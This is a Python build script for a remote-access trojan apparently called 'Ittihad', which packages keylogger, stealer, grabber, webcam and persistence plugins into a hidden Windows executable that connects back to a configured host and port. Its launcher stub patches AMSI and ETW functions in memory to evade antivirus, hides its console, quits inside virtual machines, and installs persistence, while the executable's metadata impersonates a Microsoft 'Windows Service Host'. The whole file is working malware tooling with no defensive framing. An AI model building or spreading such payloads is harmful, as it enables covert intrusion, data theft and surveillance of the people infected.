import os, re, sys, shutil, tempfile, subprocess, importlib.util, time

ROOT = os.path.dirname(os.path.abspath(__file__))
BUILDS = os.path.join(ROOT, "builds")
EXCLUDE_DIRS = {"__pycache__", "loot", "builds", ".git", "dist", "venv", ".venv"}
EXCLUDE_FILES = {"IttihadPayload.zip", "launcher.py", "server.py", "ui.py",
                 "builder.py", "builder_core.py"}
EXCLUDE_EXT = (".pyc", ".zip", ".log", ".exe", ".spec", ".db")

PLUGIN_IMPORTS = [
    "sysinfo", "shell", "files", "transfer", "screenshot", "keylogger",
    "persistence", "process", "clipboard", "webcam", "powershell", "wifi",
    "security", "uac", "stealer", "grabber", "control", "evasion", "audio",
    "client_settings", "malicious", "chat",
]

OPTIONAL_HIDDEN = {
    "PIL": ["PIL.ImageGrab", "PIL.Image"],
    "psutil": ["psutil"],
    "cv2": ["cv2"],
    "Crypto": ["Crypto.Cipher.AES"],
    "pyaes": ["pyaes"],
    "PyQt5": ["PyQt5.QtCore", "PyQt5.QtGui", "PyQt5.QtWidgets"],
}

STUB = '''import time, os, sys
time.sleep({delay})

def _armor():
    try:
        import ctypes
        k32 = ctypes.windll.kernel32
        u32 = ctypes.windll.user32
        k32.GetModuleHandleW.restype = ctypes.c_void_p
        k32.LoadLibraryW.restype = ctypes.c_void_p
        k32.GetProcAddress.restype = ctypes.c_void_p
        k32.GetProcAddress.argtypes = [ctypes.c_void_p, ctypes.c_char_p]
        k32.VirtualProtect.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_uint32, ctypes.POINTER(ctypes.c_uint32)]
        k32.VirtualProtectEx.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t, ctypes.c_uint32, ctypes.POINTER(ctypes.c_uint32)]
        for dll, fn, patch in (
            ("amsi.dll", b"AmsiScanBuffer", b"\\xB8\\x57\\x00\\x07\\x80\\xC3"),
            ("amsi.dll", b"AmsiOpenSession", b"\\x33\\xC0\\xC3"),
            ("ntdll.dll", b"EtwEventWrite", b"\\x33\\xC0\\xC3"),
            ("ntdll.dll", b"EtwEventWriteFull", b"\\x33\\xC0\\xC3"),
        ):
            try:
                h = k32.GetModuleHandleW(dll) or k32.LoadLibraryW(dll)
                if not h:
                    continue
                addr = k32.GetProcAddress(h, fn)
                if not addr:
                    continue
                old = ctypes.c_uint32()
                if k32.VirtualProtect(addr, len(patch), 0x40, ctypes.byref(old)):
                    ctypes.memmove(addr, patch, len(patch))
                    k32.VirtualProtect(addr, len(patch), old.value, ctypes.byref(old))
            except Exception:
                pass
        try:
            hwnd = k32.GetConsoleWindow()
            if hwnd:
                u32.ShowWindow(hwnd, 0)
        except Exception:
            pass
    except Exception:
        pass

_armor()
del _armor

{anti_vm}
{fortify}
import config
import core.proto
import core.loader
{plugin_imports}
import client

if __name__ == "__main__":
    client.main()
'''

ANTI_VM_BLOCK = '''import subprocess as _sp

def detect_vm():
    """Check for VM-related processes via WMI."""
    out = ""
    try:
        r = _sp.run(["wmic", "process", "get", "name"], capture_output=True, text=True,
                    creationflags=0x08000000, timeout=15)
        out = r.stdout or ""
    except Exception:
        out = ""
    if not out.strip():
        try:
            r = _sp.run(["tasklist", "/FO", "CSV", "/NH"], capture_output=True, text=True,
                        creationflags=0x08000000, timeout=15)
            out = r.stdout or ""
        except Exception:
            return False
    vm_processes = ["vmtoolsd.exe", "vmwareuser.exe", "vboxservice.exe"]
    return any(p in out.lower() for p in vm_processes)

if detect_vm():
    os._exit(0)
del detect_vm, _sp
'''

FORTIFY = '''try:
    from plugins import persistence
    persistence.install([])
except Exception:
    pass
'''

VERSION_INFO = '''VSVersionInfo(
  ffi=FixedFileInfo(
    filevers=(1, 8, 0, 0),
    prodvers=(1, 8, 0, 0),
    mask=0x3f,
    flags=0x0,
    OS=0x40004,
    fileType=0x1,
    subtype=0x0,
    date=(0, 0)
  ),
  kids=[
    StringFileInfo([
      StringTable('040904B0', [
        StringStruct('CompanyName', 'Microsoft Corporation'),
        StringStruct('FileDescription', 'Windows Service Host'),
        StringStruct('FileVersion', '1.8.0.0'),
        StringStruct('InternalName', '{name}'),
        StringStruct('OriginalFilename', '{name}.exe'),
        StringStruct('ProductName', 'Windows Service Host'),
        StringStruct('ProductVersion', '1.8.0.0')
      ])
    ]),
    VarFileInfo([VarStruct('Translation', [1033, 1200])])
  ]
)
'''


def _patch(text, key, value):
    lines, found = [], False
    for ln in text.splitlines():
        if re.match(rf"^{key}\s*=", ln):
            lines.append(f"{key} = {value}")
            found = True
        else:
            lines.append(ln)
    if not found:
        lines.append(f"{key} = {value}")
    return "\n".join(lines) + "\n"


def _stage(stage, host, port, delay, fortify, config_url="", anti_vm=False, mutex=None):
    for dirpath, dirnames, files in os.walk(ROOT):
        dirnames[:] = [d for d in dirnames if d not in EXCLUDE_DIRS]
        rel = os.path.relpath(dirpath, ROOT)
        dest = os.path.join(stage, rel) if rel != "." else stage
        os.makedirs(dest, exist_ok=True)
        for fn in files:
            if fn in EXCLUDE_FILES or fn.endswith(EXCLUDE_EXT):
                continue
            src = os.path.join(dirpath, fn)
            dst = os.path.join(dest, fn)
            if fn == "config.py":
                with open(src, "r", encoding="utf-8") as f:
                    text = f.read()
                text = _patch(text, "CONFIG_URL", repr(config_url or ""))
                text = _patch(text, "ANTI_VM", repr(bool(anti_vm)))
                text = _patch(text, "HOST", f'"{host}"')
                text = _patch(text, "PORT", str(int(port)))
                fallback = [int(port)]
                for p in (int(port) + 1, 8080, 9001):
                    if p <= 65535 and p not in fallback:
                        fallback.append(p)
                text = _patch(text, "FALLBACK_PORTS", repr(fallback))
                if mutex:
                    text = _patch(text, "MUTEX", repr(mutex))
                with open(dst, "w", encoding="utf-8") as f:
                    f.write(text)
            elif fn == "client.py":
                with open(src, "r", encoding="utf-8") as f:
                    text = f.read()
                with open(dst, "w", encoding="utf-8") as f:
                    f.write(text)
            else:
                shutil.copy2(src, dst)
    imports = "\n".join(f"import plugins.{p}" for p in PLUGIN_IMPORTS)
    with open(os.path.join(stage, "launcher.py"), "w", encoding="utf-8") as f:
        f.write(STUB.format(delay=float(delay), fortify=FORTIFY if fortify else "",
                            anti_vm=ANTI_VM_BLOCK if anti_vm else "", plugin_imports=imports))


def _hidden_imports():
    out = []
    for pkg, mods in OPTIONAL_HIDDEN.items():
        if importlib.util.find_spec(pkg):
            out.extend(mods)
    return out


def _ensure_pyinstaller():
    if importlib.util.find_spec("PyInstaller"):
        return True
    try:
        subprocess.run([sys.executable, "-m", "pip", "install", "-q", "--disable-pip-version-check", "pyinstaller"],
                       capture_output=True, timeout=300)
    except Exception:
        pass
    return importlib.util.find_spec("PyInstaller") is not None


def _free_name(out_dir, safe, progress=None):
    target = os.path.join(out_dir, f"{safe}.exe")
    if not os.path.exists(target):
        return safe
    try:
        os.remove(target)
        return safe
    except OSError:
        pass
    i = 2
    while os.path.exists(os.path.join(out_dir, f"{safe}_{i}.exe")):
        i += 1
    picked = f"{safe}_{i}"
    if progress:
        progress(f"{safe}.exe locked, building as {picked}.exe")
    return picked


def build(host, port, delay=0.0, fortify=False, name=None, out_dir=None, progress=None,
          icon=None, uac_admin=False, upx=False, config_url="", anti_vm=False):
    if not _ensure_pyinstaller():
        raise RuntimeError("PyInstaller is not installed and auto-install failed")
    out_dir = out_dir or BUILDS
    os.makedirs(out_dir, exist_ok=True)
    safe = re.sub(r"[^A-Za-z0-9_.-]", "_", name or "IttihadPayload").strip(".") or "IttihadPayload"
    safe = _free_name(out_dir, safe, progress)
    stage = tempfile.mkdtemp(prefix="ittihad_stage_")
    work = tempfile.mkdtemp(prefix="ittihad_build_")
    try:
        mutex = f"Global\\IttihadSvc-7c1e9b42-{os.urandom(3).hex()}"
        _stage(stage, host, port, delay, fortify, config_url=config_url, anti_vm=anti_vm, mutex=mutex)
        launcher = os.path.join(stage, "launcher.py")
        cmd = [
            sys.executable, "-m", "PyInstaller",
            "--onefile", "--noconsole", "--clean", "--noconfirm",
            "--log-level", "WARN",
            "--name", safe,
            "--distpath", out_dir,
            "--workpath", os.path.join(work, "work"),
            "--specpath", os.path.join(work, "spec"),
            "--paths", stage,
        ]
        if uac_admin:
            cmd.append("--uac-admin")
        if icon and os.path.isfile(icon):
            cmd += ["--icon", os.path.abspath(icon)]
        if upx:
            cmd.append("--upx-dir")
            cmd.append(os.environ.get("UPX_DIR", "."))
        for mod in _hidden_imports():
            cmd += ["--hidden-import", mod]
        if importlib.util.find_spec("Crypto"):
            cmd += ["--collect-submodules", "Crypto"]
        ver = os.path.join(work, "version.txt")
        with open(ver, "w", encoding="utf-8") as f:
            f.write(VERSION_INFO.format(name=safe))
        cmd += ["--version-file", ver]
        cmd.append(launcher)
        if progress:
            progress("compiling payload (onefile, hidden)...")
        proc = subprocess.run(cmd, cwd=stage, capture_output=True, timeout=600)
        if proc.returncode != 0:
            tail = (proc.stderr or proc.stdout).decode("utf-8", "replace")[-1500:]
            if "PermissionError" in tail and "Access is denied" in tail:
                raise RuntimeError(f"{safe}.exe is locked, close the running payload or use another name")
            raise RuntimeError(f"PyInstaller failed:\n{tail}")
        exe = os.path.join(out_dir, f"{safe}.exe")
        if not os.path.isfile(exe):
            raise RuntimeError("PyInstaller finished but exe not found")
        return {
            "path": exe,
            "size": os.path.getsize(exe),
            "host": host,
            "port": int(port),
            "delay": float(delay),
            "fortify": bool(fortify),
            "uac_admin": bool(uac_admin),
            "name": safe,
            "config_url": config_url,
            "anti_vm": bool(anti_vm),
        }
    finally:
        shutil.rmtree(stage, ignore_errors=True)
        shutil.rmtree(work, ignore_errors=True)
